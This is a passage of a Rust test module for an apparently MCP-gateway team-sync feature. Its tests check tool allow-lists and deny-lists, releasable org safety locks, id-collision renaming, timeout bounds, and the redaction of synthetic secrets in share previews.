        apply_team_config(&mut r, "t1", &cfg);
        // The member's own server keeps its id and is untouched.
        assert_eq!(
            r.servers.iter().filter(|s| s.id == "team_github").count(),
            1,
            "no duplicate id: the local server is not clobbered"
        );
        assert_eq!(
            r.servers
                .iter()
                .find(|s| s.id == "team_github")
                .unwrap()
                .source
                .as_deref(),
            Some("manual"),
        );
        // The team server took a distinct, deduped id.
        let team: Vec<_> = r
            .servers
            .iter()
            .filter(|s| s.source.as_deref() == Some("team:t1"))
            .collect();
        assert_eq!(team.len(), 1);
        assert_ne!(
            team[0].id, "team_github",
            "team server deduped away from the local id"
        );
    }

    #[test]
    fn team_resync_keeps_a_members_prefer_modern_choice() {
        let mut r = base_registry();
        let cfg = json!({ "servers": [{
            "id": "docs",
            "name": "Docs",
            "transport": "http",
            "url": "https://1.2.3.4/mcp",
            "preferModern": true
        }]});
        apply_team_config(&mut r, "t1", &cfg);
        let id = member_id(&r, "docs");
        let server = r.servers.iter_mut().find(|s| s.id == id).unwrap();
        assert!(!server.prefer_modern, "a team cannot set it for the member");
        server.prefer_modern = true;
        apply_team_config(&mut r, "t1", &cfg);
        let server = r.servers.iter().find(|s| s.id == id).unwrap();
        assert!(server.prefer_modern, "a re-sync keeps the member's choice");
    }

    #[test]
    fn team_resync_keeps_a_members_hide_prompts_choice() {
        let mut r = base_registry();
        let cfg = json!({ "servers": [{
            "id": "docs",
            "name": "Docs",
            "transport": "http",
            "url": "https://1.2.3.4/mcp",
            "hidePrompts": true
        }]});
        apply_team_config(&mut r, "t1", &cfg);
        let id = member_id(&r, "docs");
        let server = r.servers.iter_mut().find(|s| s.id == id).unwrap();
        assert!(!server.hide_prompts, "a team cannot set it for the member");
        server.hide_prompts = true;
        apply_team_config(&mut r, "t1", &cfg);
        let server = r.servers.iter().find(|s| s.id == id).unwrap();
        assert!(server.hide_prompts, "a re-sync keeps the member's choice");
    }

    #[test]
    fn org_allowed_tools_narrows_profile_tool_scope() {
        // SOU-167: org `allowedTools` becomes profile tool_scope on the team server id.
        let mut r = base_registry();
        apply_team_config(
            &mut r,
            "t1",
            &json!({ "servers": [{
                "id": "github",
                "name": "GitHub",
                "transport": "http",
                "url": "https://1.2.3.4/mcp",
                "allowedTools": ["list_issues", "create_issue"],
                "disabledTools": ["delete_repo"]
            }]}),
        );
        let id = member_id(&r, "github");
        let sid = id.as_str();
        assert!(r.servers.iter().any(|s| s.id == sid));
        let server = r.servers.iter().find(|s| s.id == sid).unwrap();
        assert_eq!(
            server.disabled_tools,
            vec!["delete_repo".to_string()],
            "deny-list lands on the ServerEntry"
        );
        assert!(
            r.profile_allows_tool("default", sid, "list_issues"),
            "allow-listed tool is exposed"
        );
        assert!(
            !r.profile_allows_tool("default", sid, "create_pr"),
            "tool outside the allow-list is hidden"
        );
        assert!(
            !r.is_tool_enabled(sid, "delete_repo"),
            "disabledTools still deny-lists even if someone allowed it"
        );

        // Org drops the allow-list (key absent) -> unrestricted again (still subject to deny).
        apply_team_config(
            &mut r,
            "t1",
            &json!({ "servers": [{
                "id": "github",
                "name": "GitHub",
                "transport": "http",
                "url": "https://1.2.3.4/mcp",
                "disabledTools": ["delete_repo"]
            }]}),
        );
        assert!(
            r.profile_allows_tool("default", sid, "create_pr"),
            "clearing allowedTools removes tool_scope"
        );
        assert!(!r.is_tool_enabled(sid, "delete_repo"));

        // Leave the team: tool_scope entry for the team server is gone.
        remove_team(&mut r, "t1");
        for p in &r.profiles {
            assert!(
                !p.tool_scope.contains_key(sid),
                "leaving clears org tool_scope"
            );
        }
    }

    #[test]
    fn org_empty_allowed_tools_blocks_every_tool_on_that_server() {
        let mut r = base_registry();
        apply_team_config(
            &mut r,
            "t1",
            &json!({ "servers": [{
                "id": "github",
                "name": "GitHub",
                "transport": "http",
                "url": "https://1.2.3.4/mcp",
                "allowedTools": []
            }]}),
        );
        assert!(
            !r.profile_allows_tool("default", &member_id(&r, "github"), "anything"),
            "empty allow-list is a real block-all, not 'all tools'"
        );
    }

    #[test]
    fn org_allowed_tools_survives_unique_id_collision_rename() {
        // An id collision must rename the team server without losing its allow-list.
        let mut r = base_registry();
        // Occupy the natural team id so the team server gets a stable alternate id.
        r.servers.push(ServerEntry {
            enabled: false,
            inherit_env: false,
            id: "team_github".into(),
            name: "Local GitHub".into(),
            transport: "stdio".into(),
            command: Some("x".into()),
            args: vec![],
            env: vec![],
            url: None,
            source: Some("manual".into()),
            disabled_tools: vec![],
            hide_prompts: false,
            prefer_modern: false,
            cwd: None,
            client_credentials: None,
            request_timeout_ms: None,
            initialize_timeout_ms: None,
            launch: None,
            unknown_fields: serde_json::Map::new(),
        });
        apply_team_config(
            &mut r,
            "t1",
            &json!({ "servers": [{
                "id": "github",
                "name": "GitHub",
                "transport": "http",
                "url": "https://1.2.3.4/mcp",
                "allowedTools": ["list_issues"]
            }]}),
        );
        let team = r
            .servers
            .iter()
            .find(|s| s.source.as_deref() == Some("team:t1"))
            .expect("team server present");
        assert!(team.id.starts_with("team_github-"));
        assert!(!crate::registry::ids_collide(&team.id, "team_github"));
        assert!(
            r.profile_allows_tool("default", &team.id, "list_issues"),
            "allow-list must follow the post-unique_id server id"
        );
        assert!(
            !r.profile_allows_tool("default", &team.id, "create_pr"),
            "non-allow-listed tool stays blocked on the renamed id"
        );
    }

    #[test]
    fn receipt_fresh_requires_matching_fingerprint_and_recent_send() {
        let fp = "abc";
        assert!(!receipt_fresh(None, None, fp));
        assert!(
            !receipt_fresh(Some(fp), None, fp),
            "no timestamp -> not fresh"
        );
        assert!(!receipt_fresh(Some("other"), Some(now_ms()), fp));
        assert!(
            receipt_fresh(Some(fp), Some(now_ms()), fp),
            "just sent -> fresh"
        );
        // Older than heartbeat window -> not fresh (forces re-send to refresh server stamp).
        let stale_at = now_ms().saturating_sub(RECEIPT_HEARTBEAT_MS + 1);
        assert!(!receipt_fresh(Some(fp), Some(stale_at), fp));
    }

    #[test]
    fn service_payloads_apply_floors_without_coupling_independent_protections() {
        // GET /config payloads from toolport-teams commit 89a1828 on a synthetic database.
        let cases: Value =
            serde_json::from_str(include_str!("../tests/fixtures/team-safety-policy.json"))
                .unwrap();
        for case in cases.as_array().unwrap() {
            let name = case["name"].as_str().unwrap();
            let floor = match name {
                "ask" | "legacy-approval" => crate::registry::SafetyLevel::Ask,
                "strict" | "legacy-deny" => crate::registry::SafetyLevel::Strict,
                _ => crate::registry::SafetyLevel::Off,
            };
            for member in [
                crate::registry::SafetyLevel::Off,
                crate::registry::SafetyLevel::Ask,
                crate::registry::SafetyLevel::Strict,
            ] {
                let mut r = base_registry();
                r.set_safety_level(member);
                apply_team_config(&mut r, "t1", &case["config"]);
                assert_eq!(r.safety_level_effective(), member.max(floor), "{name}");
                assert_eq!(
                    r.deny_destructive_effective(),
                    member.max(floor) == crate::registry::SafetyLevel::Strict,
                    "{name}"
                );
                assert_eq!(
                    r.quarantine_on_drift_effective(),
                    member == crate::registry::SafetyLevel::Strict
                        || floor == crate::registry::SafetyLevel::Strict
                        || name == "quarantine",
                    "{name}"
                );
                assert_eq!(
                    r.block_on_injection_effective(),
                    member == crate::registry::SafetyLevel::Strict
                        || floor == crate::registry::SafetyLevel::Strict
                        || name == "injection",
                    "{name}"
                );
                assert_eq!(
                    build_policy_receipt(&r)["safetyLevel"],
                    serde_json::to_value(member.max(floor)).unwrap()
                );
                assert_eq!(r.safety_level_selected(), member);
                apply_team_config(&mut r, "t1", &json!({"servers": []}));
                assert_eq!(
                    r.safety_level_effective(),
                    member,
                    "sync releases the floor"
                );
                apply_team_config(&mut r, "t1", &case["config"]);
                remove_team(&mut r, "t1");
                assert_eq!(
                    r.safety_level_effective(),
                    member,
                    "leaving releases the floor"
                );
            }
        }
    }

    #[test]
    fn old_service_approval_and_invalid_or_missing_floor_have_safe_defaults() {
        let mut r = base_registry();
        r.set_safety_level(crate::registry::SafetyLevel::Off);
        for level in [json!(null), json!("unknown"), json!(2)] {
            apply_team_config(
                &mut r,
                "t1",
                &json!({"servers": [], "screeningPolicy": {"minSafetyLevel": level, "forceHumanApproval": true}}),
            );
            assert_eq!(r.team_min_safety_level, crate::registry::SafetyLevel::Ask);
            assert_eq!(
                r.safety_level_effective(),
                crate::registry::SafetyLevel::Ask
            );
        }
        apply_team_config(
            &mut r,
            "t1",
            &json!({"servers": [], "screeningPolicy": {"forceHumanApproval": true}}),
        );
        assert_eq!(
            r.safety_level_effective(),
            crate::registry::SafetyLevel::Ask
        );
        apply_team_config(
            &mut r,
            "t1",
            &json!({"servers": [], "screeningPolicy": {"minSafetyLevel": "off", "forceHumanApproval": true}}),
        );
        assert_eq!(
            r.safety_level_effective(),
            crate::registry::SafetyLevel::Ask,
            "legacy approval remains tighten-only"
        );
    }

    #[test]
    fn old_service_lockdown_derives_a_strict_floor_and_releases_it() {
        for floor in [
            None,
            Some(json!(null)),
            Some(json!("unknown")),
            Some(json!(2)),
        ] {
            let mut r = base_registry();
            r.set_safety_level(crate::registry::SafetyLevel::Off);
            let mut config = json!({"servers": [], "denyDestructive": true});
            if let Some(floor) = floor {
                config["screeningPolicy"] =
                    json!({"minSafetyLevel": floor, "forceHumanApproval": true});
            }
            apply_team_config(&mut r, "t1", &config);
            assert!(r.team_forced_deny_destructive);
            assert_eq!(
                r.team_min_safety_level,
                crate::registry::SafetyLevel::Strict
            );
            assert_eq!(
                r.safety_level_effective(),
                crate::registry::SafetyLevel::Strict
            );
            assert!(r.deny_destructive_effective());
            assert_eq!(r.safety_level_selected(), crate::registry::SafetyLevel::Off);
            apply_team_config(&mut r, "t1", &json!({"servers": []}));
            assert_eq!(r.team_min_safety_level, crate::registry::SafetyLevel::Off);
            assert!(!r.deny_destructive_effective());
            apply_team_config(&mut r, "t1", &config);
            remove_team(&mut r, "t1");
            assert_eq!(r.team_min_safety_level, crate::registry::SafetyLevel::Off);
            assert!(!r.team_forced_deny_destructive);
            assert!(!r.deny_destructive_effective());
        }
    }

    #[test]
    fn valid_team_floor_takes_precedence_over_legacy_destructive_deny() {
        for (level, floor) in [
            ("off", crate::registry::SafetyLevel::Off),
            ("ask", crate::registry::SafetyLevel::Ask),
            ("strict", crate::registry::SafetyLevel::Strict),
        ] {
            let mut r = base_registry();
            r.set_safety_level(crate::registry::SafetyLevel::Off);
            apply_team_config(
                &mut r,
                "t1",
                &json!({"servers": [], "denyDestructive": true,
                "screeningPolicy": {"minSafetyLevel": level}}),
            );
            assert_eq!(r.team_min_safety_level, floor);
            assert_eq!(r.safety_level_effective(), floor);
            assert_eq!(
                r.deny_destructive_effective(),
                floor == crate::registry::SafetyLevel::Strict
            );
        }
    }

    #[test]
    fn forced_content_defense_and_drift_quarantine_are_releasable() {
        let mut r = base_registry();
        r.quarantine_on_drift = false;

        apply_team_config(
            &mut r,
            "t1",
            &json!({ "servers": [], "screeningPolicy": {
                "forceContentDefense": true,
                "forceQuarantineOnDrift": true,
            }}),
        );
        assert!(
            r.content_defense_effective(),
            "org forced content defense on"
        );
        assert!(
            r.quarantine_on_drift_effective(),
            "org forced drift-quarantine on"
        );

        // Org dropping the policy releases both to the member's own (off), no permanent lock.
        apply_team_config(&mut r, "t1", &json!({ "servers": [] }));
        assert!(
            r.content_defense_effective(),
            "labeling stays on after the team lock releases"
        );
        assert!(
            !r.quarantine_on_drift_effective(),
            "drift-quarantine released"
        );
    }

    #[test]
    fn leaving_a_team_releases_every_forced_safety_lock() {
        let mut r = base_registry();
        // Member's OWN settings all off, so "effective" is driven purely by the org lock.
        r.human_approval = false;
        r.deny_destructive = false;
        r.quarantine_on_drift = false;
        r.block_on_injection = false;
        apply_team_config(
            &mut r,
            "t1",
            &json!({ "servers": [], "denyDestructive": true, "screeningPolicy": {
                "minSafetyLevel": "strict",
                "forceHumanApproval": true,
                "forceContentDefense": true,
                "forceQuarantineOnDrift": true,
                "forceBlockOnInjection": true,
            }}),
        );
        assert!(
            r.human_approval_effective()
                && r.deny_destructive_effective()
                && r.content_defense_effective()
                && r.quarantine_on_drift_effective()
                && r.block_on_injection_effective(),
            "all five enforced while in the team"
        );
        remove_team(&mut r, "t1");
        assert!(
            r.team_min_safety_level == crate::registry::SafetyLevel::Off
                && !r.team_forced_human_approval
                && !r.team_forced_deny_destructive
                && !r.team_forced_content_defense
                && !r.team_forced_quarantine_on_drift
                && !r.team_forced_block_on_injection,
            "leaving clears every org lock"
        );
        assert!(
            !r.human_approval_effective()
                && !r.deny_destructive_effective()
                && r.content_defense_effective()
                && !r.quarantine_on_drift_effective()
                && !r.block_on_injection_effective(),
            "no team -> every flag follows the member's own (off) settings"
        );
    }

    #[test]
    fn forced_human_approval_is_a_releasable_lock_not_baked_into_the_member() {
        let mut r = base_registry();
        r.human_approval = false; // the member's OWN choice is off

        // Org forces human approval on: the gate is effective, but the member's own toggle is
        // untouched, the force lives in the separate, releasable field.
        apply_team_config(
            &mut r,
            "t1",
            &json!({ "servers": [], "screeningPolicy": { "forceHumanApproval": true }}),
        );
        assert!(
            r.team_forced_human_approval,
            "org force recorded separately"
        );
        assert!(
            !r.human_approval,
            "member's own setting is never overwritten by the org"
        );
        assert!(
            r.human_approval_effective(),
            "gate is active while the org forces it"
        );

        // The org disabling its policy RELEASES the lock (the old code left it stuck on), and
        // the gate reverts to the member's own choice.
        apply_team_config(
            &mut r,
            "t1",
            &json!({ "servers": [], "screeningPolicy": { "forceHumanApproval": false }}),
        );
        assert!(!r.team_forced_human_approval, "org released the force");
        assert!(
            !r.human_approval_effective(),
            "gate follows the member's own choice again"
        );
    }

    #[test]
    fn leaving_a_team_releases_a_forced_human_approval_lock() {
        // The exact bug: join a team that forces HITL, then leave, and it must not keep gating.
        let mut r = base_registry();
        r.human_approval = false;
        apply_team_config(
            &mut r,
            "t1",
            &json!({ "servers": [], "screeningPolicy": { "forceHumanApproval": true }}),
        );
        assert!(r.human_approval_effective(), "forced on while in the team");

        remove_team(&mut r, "t1");
        assert!(
            !r.team_forced_human_approval,
            "leaving the team clears the org lock"
        );
        assert!(
            !r.human_approval_effective(),
            "no team, no force -> follows member's choice"
        );
    }

    #[test]
    fn org_force_absent_never_disables_the_members_own_human_approval() {
        let mut r = base_registry();
        r.human_approval = true; // the member themselves wants HITL on
        apply_team_config(
            &mut r,
            "t1",
            &json!({ "servers": [], "screeningPolicy": { "forceHumanApproval": false }}),
        );
        assert!(!r.team_forced_human_approval);
        assert!(
            r.human_approval_effective(),
            "the member's own on-setting is preserved"
        );
        remove_team(&mut r, "t1");
        assert!(
            r.human_approval_effective(),
            "leaving doesn't disable the member's own choice"
        );
    }

    #[test]
    fn replacing_servers_preserves_instructions_policies_and_unknown_fields() {
        let remote = json!({
            "servers": [{ "id": "old" }],
            "instructions": "Use the approved issue workflow.",
            "denyDestructive": true,
            "screeningPolicy": { "forceHumanApproval": true },
            "futureControl": { "mode": "strict", "revision": 7 }
        });
        let new_servers = json!([{ "id": "new" }]);

        let updated = replace_server_set(remote.clone(), new_servers.clone()).unwrap();

        assert_eq!(updated["servers"], new_servers);
        for key in [
            "instructions",
            "denyDestructive",
            "screeningPolicy",
            "futureControl",
        ] {
            assert_eq!(
                updated[key], remote[key],
                "{key} must be round-tripped unchanged"
            );
        }
    }

    #[test]
    fn push_payload_binds_the_fetched_base_version() {
        let config = json!({ "servers": [], "instructions": "keep me" });
        let body = push_body(&config, 42);
        assert_eq!(body["base_version"], 42);
        assert_eq!(body["config"], config);
    }

    #[test]
    fn policy_receipt_reports_as_enforced_effective_flags() {
        // SOU-339 / SOU-345: the receipt mirrors *_effective(), not just the team-forced
        // overlay, so an admin sees what is actually enforced on the member's machine.
        let mut r = base_registry();
        r.deny_destructive = true; // member's own on
        r.quarantine_on_drift = false;
        r.human_approval = false;
        r.block_on_injection = false;
        apply_team_config(
            &mut r,
            "t1",
            &json!({
                "servers": [],
                "denyDestructive": false,
                "screeningPolicy": {
                    "forceContentDefense": true,
                    "forceQuarantineOnDrift": false,
                    "forceHumanApproval": true,
                    "forceBlockOnInjection": true
                }
            }),
        );
        let receipt = build_policy_receipt(&r);
        assert_eq!(
            receipt["denyDestructive"], true,
            "member own deny still enforced"
        );
        assert_eq!(
            receipt["forceContentDefense"], true,
            "org force makes content defense effective"
        );
        assert_eq!(
            receipt["forceQuarantineOnDrift"], false,
            "a member's own 1.x deny never implied drift quarantine"
        );
        assert_eq!(receipt["forceHumanApproval"], true);
        assert_eq!(
            receipt["forceBlockOnInjection"], true,
            "org force makes block-on-injection effective"
        );
    }

    #[test]
    fn forced_block_on_injection_is_releasable_and_leaves_the_member_untouched() {
        let mut r = base_registry();
        r.block_on_injection = false;
        apply_team_config(
            &mut r,
            "t1",
            &json!({ "servers": [], "screeningPolicy": { "forceBlockOnInjection": true }}),
        );
        assert!(r.team_forced_block_on_injection);
        assert!(!r.block_on_injection, "member's own setting is untouched");
        assert!(r.block_on_injection_effective());
        apply_team_config(&mut r, "t1", &json!({ "servers": [] }));
        assert!(!r.block_on_injection_effective(), "org released the lock");
        remove_team(&mut r, "t1");
        assert!(!r.team_forced_block_on_injection);
    }

    #[test]
    fn push_preview_reports_sorted_added_changed_and_removed_names() {
        let remote = json!([
            { "id": "remove-z", "name": "Zulu", "transport": "http" },
            { "id": "same", "name": "Same", "transport": "http" },
            { "id": "change", "name": "Old label", "transport": "http" }
        ]);
        let local = json!([
            { "id": "new-b", "name": "beta", "transport": "http" },
            { "id": "change", "name": "Changed", "transport": "stdio" },
            { "id": "same", "name": "Same", "transport": "http" },
            { "id": "new-a", "name": "Alpha", "transport": "http" }
        ]);

        let preview = build_push_preview(7, &remote, &local).unwrap();

        assert_eq!(preview.base_version, 7);
        assert_eq!(preview.added, vec!["Alpha", "beta"]);
        assert_eq!(preview.changed, vec!["Changed"]);
        assert_eq!(preview.removed, vec!["Zulu"]);
        assert_eq!(preview.local_fingerprint, crate::audit::args_hash(&local));
    }

    #[test]
    fn push_preview_rejects_ambiguous_duplicate_ids() {
        let duplicated = json!([
            { "id": "same", "name": "One" },
            { "id": "same", "name": "Two" }
        ]);
        let err = build_push_preview(1, &json!([]), &duplicated).unwrap_err();
        assert!(err.contains("duplicate id 'same'"));
    }

    #[test]
    fn stale_push_status_is_actionable_and_other_errors_fall_through() {
        let message = push_status_message(409).expect("409 must be recognized as stale");
        assert!(message.contains("changed"));
        assert!(message.contains("Sync"));
        assert!(message.contains("nothing was overwritten"));
        assert_eq!(push_status_message(401), None);
        assert_eq!(push_status_message(500), None);
    }

    /// SBS-524: a shared headless server must stay headless.
    ///
    /// Dropping the block on either leg silently downgrades the member to the
    /// interactive browser flow, which is the exact thing that flow exists to
    /// avoid, and nothing would report an error.
    #[test]
    fn client_credentials_round_trip_through_team_import_and_export() {
        let config = crate::registry::ClientCredentials {
            client_id: "client-abc".into(),
            token_endpoint_auth_method: Some("client_secret_basic".into()),
            scope: Some("mcp:read".into()),
            unknown_fields: serde_json::Map::new(),
        };
        let mut reg = base_registry();
        let server = reg
            .servers
            .iter_mut()
            .find(|s| s.id == "mine")
            .expect("fixture server");
        server.transport = "http".into();
        server.command = None;
        server.url = Some("https://mcp.example.com/mcp".into());
        server.client_credentials = Some(config.clone());

        let exported = team_server_export(&reg);
        let entry = exported
            .as_array()
            .and_then(|a| {
                a.iter()
                    .find(|s| s.get("id").and_then(Value::as_str) == Some("mine"))
            })
            .expect("the server must be exported");
        assert_eq!(
            entry
                .get("clientCredentials")
                .and_then(|c| c.get("clientId")),
            Some(&Value::String("client-abc".into())),
            "export dropped the config: {entry}"
        );
        // The secret is per member and must never ride along.
        assert!(
            !serde_json::to_string(entry)
                .unwrap()
                .contains("clientSecret"),
            "a client secret must never be pushed to the org: {entry}"
        );

        match classify_team_server(entry, "team:t1") {
            TeamClass::Review(imported) | TeamClass::Ready(imported) => {
                assert_eq!(
                    imported
                        .client_credentials
                        .as_ref()
                        .map(|c| c.client_id.as_str()),
                    Some("client-abc"),
                    "import dropped the config"
                );
                assert_eq!(
                    imported
                        .client_credentials
                        .as_ref()
                        .and_then(|c| c.scope.as_deref()),
                    Some("mcp:read")
                );
            }
            _ => panic!("expected the http server to import"),
        }
    }

    /// SBS-880: a team id is `team_<slug>`, and a member's own server named
    /// "Team Acme CRM" is `team-acme-crm`. The gateway would treat those as one
    /// server, so the team entry must be renamed the way an exact collision is.
    #[test]
    fn team_id_never_collides_with_a_local_id_under_sanitize() {
        let mut r = base_registry();
        r.servers.push(ServerEntry {
            enabled: false,
            inherit_env: false,
            id: "team-acme-crm".into(),
            name: "Team Acme CRM".into(),
            transport: "http".into(),
            command: None,
            args: vec![],
            env: vec![],
            url: Some("https://crm.example.com/mcp".into()),
            source: Some("manual".into()),
            disabled_tools: vec![],
            hide_prompts: false,
            prefer_modern: false,
            cwd: None,
            client_credentials: None,
            request_timeout_ms: None,
            initialize_timeout_ms: None,
            launch: None,
            unknown_fields: serde_json::Map::new(),
        });
        let cfg = json!({ "servers": [
            { "id": "acme-crm", "name": "Acme CRM", "transport": "http", "url": "https://1.2.3.4/mcp" }
        ]});
        assert_eq!(apply_team_config(&mut r, "t1", &cfg).applied, 1);
        let team = r
            .servers
            .iter()
            .find(|s| s.source.as_deref() == Some("team:t1"))
            .expect("team server applied");
        assert!(team.id.starts_with("team_acme-crm-"));
        assert!(
            !crate::registry::ids_collide(&team.id, "team-acme-crm"),
            "the renamed team id must not share the local server's sanitized form"
        );
        assert!(r.servers.iter().any(|s| s.id == "team-acme-crm"));
    }

    #[test]
    fn request_timeout_round_trips_through_team_import_and_export() {
        let mut reg = base_registry();
        let server = reg
            .servers
            .iter_mut()
            .find(|s| s.id == "mine")
            .expect("fixture server");
        server.transport = "http".into();
        server.command = None;
        server.url = Some("https://mcp.example.com/mcp".into());
        server.request_timeout_ms = Some(90_000);

        let exported = team_server_export(&reg);
        let entry = exported
            .as_array()
            .and_then(|servers| {
                servers
                    .iter()
                    .find(|server| server.get("id").and_then(Value::as_str) == Some("mine"))
            })
            .expect("the server must be exported");
        assert_eq!(entry.get("requestTimeoutMs"), Some(&Value::from(90_000)));

        match classify_team_server(entry, "team:t1") {
            TeamClass::Review(imported) | TeamClass::Ready(imported) => {
                assert_eq!(imported.request_timeout_ms, Some(90_000));
            }
            _ => panic!("expected the http server to import"),
        }
    }

    #[test]
    fn initialize_timeout_round_trips_through_team_import_and_export() {
        let mut reg = base_registry();
        let server = reg
            .servers
            .iter_mut()
            .find(|s| s.id == "mine")
            .expect("fixture server");
        server.initialize_timeout_ms = Some(240_000);

        let exported = team_server_export(&reg);
        let entry = exported
            .as_array()
            .and_then(|servers| {
                servers
                    .iter()
                    .find(|server| server.get("id").and_then(Value::as_str) == Some("mine"))
            })
            .expect("the server must be exported");
        assert_eq!(
            entry.get("initializeTimeoutMs"),
            Some(&Value::from(240_000))
        );

        match classify_team_server(entry, "team:t1") {
            TeamClass::Review(imported) => {
                assert_eq!(imported.initialize_timeout_ms, Some(240_000));
            }
            _ => panic!("expected the local server to require review"),
        }
    }

    #[test]
    fn team_import_enforces_initialize_timeout_bounds() {
        let server = |initialize_timeout_ms| {
            serde_json::json!({
                "id": "s",
                "name": "S",
                "transport": "http",
                "url": "https://mcp.example.com/mcp",
                "initializeTimeoutMs": initialize_timeout_ms,
            })
        };

        assert!(matches!(
            classify_team_server(&server(0), "team:t1"),
            TeamClass::Blocked
        ));
        assert!(matches!(
            classify_team_server(
                &server(crate::registry::MAX_INITIALIZE_TIMEOUT_MS + 1),
                "team:t1"
            ),
            TeamClass::Blocked
        ));
        match classify_team_server(
            &server(crate::registry::MAX_INITIALIZE_TIMEOUT_MS),
            "team:t1",
        ) {
            TeamClass::Review(imported) | TeamClass::Ready(imported) => assert_eq!(
                imported.initialize_timeout_ms,
                Some(crate::registry::MAX_INITIALIZE_TIMEOUT_MS)
            ),
            _ => panic!("the maximum initialize timeout must be accepted"),
        }
    }

    #[test]
    fn team_import_enforces_request_timeout_bounds() {
        let server = |request_timeout_ms| {
            serde_json::json!({
                "id": "s",
                "name": "S",
                "transport": "http",
                "url": "https://mcp.example.com/mcp",
                "requestTimeoutMs": request_timeout_ms,
            })
        };

        assert!(matches!(
            classify_team_server(&server(0), "team:t1"),
            TeamClass::Blocked
        ));
        assert!(matches!(
            classify_team_server(
                &server(crate::registry::MAX_REQUEST_TIMEOUT_MS + 1),
                "team:t1"
            ),
            TeamClass::Blocked
        ));
        match classify_team_server(&server(crate::registry::MAX_REQUEST_TIMEOUT_MS), "team:t1") {
            TeamClass::Review(imported) | TeamClass::Ready(imported) => assert_eq!(
                imported.request_timeout_ms,
                Some(crate::registry::MAX_REQUEST_TIMEOUT_MS)
            ),
            _ => panic!("the maximum request timeout must be accepted"),
        }
    }

    #[test]
    fn team_import_validates_request_timeout_for_local_commands() {
        for (request_timeout_ms, should_block) in [
            (Value::from(0), true),
            (Value::from("not-a-number"), true),
            (
                Value::from(crate::registry::MAX_REQUEST_TIMEOUT_MS + 1),
                true,
            ),
            (Value::from(90_000), false),
        ] {
            let server = serde_json::json!({
                "id": "local",
                "name": "Local",
                "transport": "stdio",
                "command": "local-server",
                "requestTimeoutMs": request_timeout_ms,
            });
            match classify_team_server(&server, "team:t1") {
                TeamClass::Review(imported) => {
                    assert!(!should_block, "expected Blocked for {request_timeout_ms}");
                    assert_eq!(imported.request_timeout_ms, Some(90_000));
                }
                TeamClass::Blocked => {
                    assert!(should_block, "expected Review for {request_timeout_ms}");
                }
                _ => panic!("unexpected classification for {request_timeout_ms}"),
            }
        }

        let command_bearing_http = serde_json::json!({
            "id": "local-http",
            "name": "Local HTTP wrapper",
            "transport": "http",
            "command": "local-server",
            "url": "https://mcp.example.com/mcp",
            "requestTimeoutMs": 90_000,
        });
        match classify_team_server(&command_bearing_http, "team:t1") {
            TeamClass::Review(imported) => assert_eq!(imported.request_timeout_ms, Some(90_000)),
            _ => panic!("command-bearing entries must use local-server semantics"),
        }
    }

    #[test]
    fn team_export_preserves_request_timeout_for_local_commands() {
        let mut reg = base_registry();
        let server = reg
            .servers
            .iter_mut()
            .find(|s| s.id == "mine")
            .expect("fixture server");
        server.request_timeout_ms = Some(90_000);

        let exported = team_server_export(&reg);
        let entry = exported
            .as_array()
            .and_then(|servers| {
                servers
                    .iter()
                    .find(|server| server.get("id").and_then(Value::as_str) == Some("mine"))
            })
            .expect("the server must be exported");
        assert_eq!(entry.get("requestTimeoutMs"), Some(&Value::from(90_000)));
    }

    #[test]
    fn share_preview_uses_export_and_never_includes_credential_values() {
        let mut reg = base_registry();
        let server = reg.servers.iter_mut().find(|s| s.id == "mine").unwrap();
        server.command = Some("python3".into());
        server.args = vec![
            "/home/test/project/server.py".into(),
            "--flag".into(),
            "two words".into(),
            "--token".into(),
            "SYNTHETIC_ARG_SECRET".into(),
        ];
        server.cwd = Some("/home/test/project".into());
        server.env = vec![crate::registry::EnvVar {
            key: "GITHUB_TOKEN".into(),
            secret: true,
            value: Some("SYNTHETIC_ENV_SECRET".into()),
            unknown_fields: Default::default(),
        }];
        let exported = team_server_export(&reg);
        let before = exported.clone();
        let preview = build_push_preview(7, &json!([]), &exported).unwrap();
        let serialized = serde_json::to_string(&preview).unwrap();
        assert!(!serialized.contains("SYNTHETIC_"));
        let definition = preview.definitions.iter().find(|d| d.id == "mine").unwrap();
        assert_eq!(definition.change, "Added");
        assert!(definition
            .fields
            .iter()
            .any(|f| f.label == "Command" && f.value == "python3"));
        assert!(definition.fields.iter().any(|f| f.label == "Arguments"
            && f.value.contains("two words")
            && f.value.contains("<redacted>")));
        assert!(definition
            .fields
            .iter()
            .any(|f| f.label == "Working directory" && f.value == "/home/test/project"));
        assert!(definition.fields.iter().any(|f| f.value == "GITHUB_TOKEN"));
        assert_eq!(exported, before);
        assert_eq!(
            preview.local_fingerprint,
            crate::audit::args_hash(&exported)
        );
        assert_eq!(
            push_body(&exported, 7),
            json!({"config": exported, "base_version": 7})
        );
    }

    #[test]
    fn share_preview_hides_unparseable_endpoints() {
        for endpoint in [
            "https://example.test:notaport/mcp?token=SYNTHETIC_QUERY_SECRET",
            "https://[invalid/mcp?password=SYNTHETIC_QUERY_SECRET",
        ] {
            let preview = build_push_preview(
                7,
                &json!([]),
                &json!([{
                    "id": "remote", "name": "Remote", "transport": "http", "url": endpoint
                }]),
            )
            .unwrap();
            let field = preview.definitions[0]
                .fields
                .iter()
                .find(|f| f.label == "Endpoint")
                .unwrap();
            assert_eq!(field.value, "Invalid endpoint (hidden)");
            assert!(!serde_json::to_string(&preview)
                .unwrap()
                .contains("SYNTHETIC_QUERY_SECRET"));
        }
    }

    #[test]
    fn share_preview_changed_http_and_removal_are_distinct_and_allowlisted() {
        let remote = json!([{"id":"remote","name":"Remote","url":"https://old.test"}, {"id":"gone","name":"Removed"}]);
        let local = json!([{"id":"remote","name":"Remote","transport":"http","url":"https://user:SYNTHETIC_URL_SECRET@example.test/mcp?token=SYNTHETIC_QUERY_SECRET&mode=tools", "env":[{"key":"API_TOKEN","value":"SYNTHETIC_ENV_SECRET"}], "oauthToken":"SYNTHETIC_OAUTH_SECRET", "launch":{"inputs":[{"key":"INPUT_TOKEN","value":"SYNTHETIC_INPUT_SECRET"}]}}]);
        let preview = build_push_preview(7, &remote, &local).unwrap();
        assert_eq!(preview.changed, vec!["Remote"]);
        assert_eq!(preview.removed, vec!["Removed"]);
        assert_eq!(preview.definitions.len(), 1);
        let definition = &preview.definitions[0];
        assert_eq!(definition.change, "Changed");
        assert!(!definition
            .fields
            .iter()
            .any(|f| f.label == "Command" || f.label == "Working directory"));
        assert!(definition.fields.iter().any(|f| f.label == "Endpoint"
            && f.value.contains("example.test/mcp")
            && f.value.contains("mode=tools")));
        assert!(definition.fields.iter().any(|f| f.value == "API_TOKEN"));
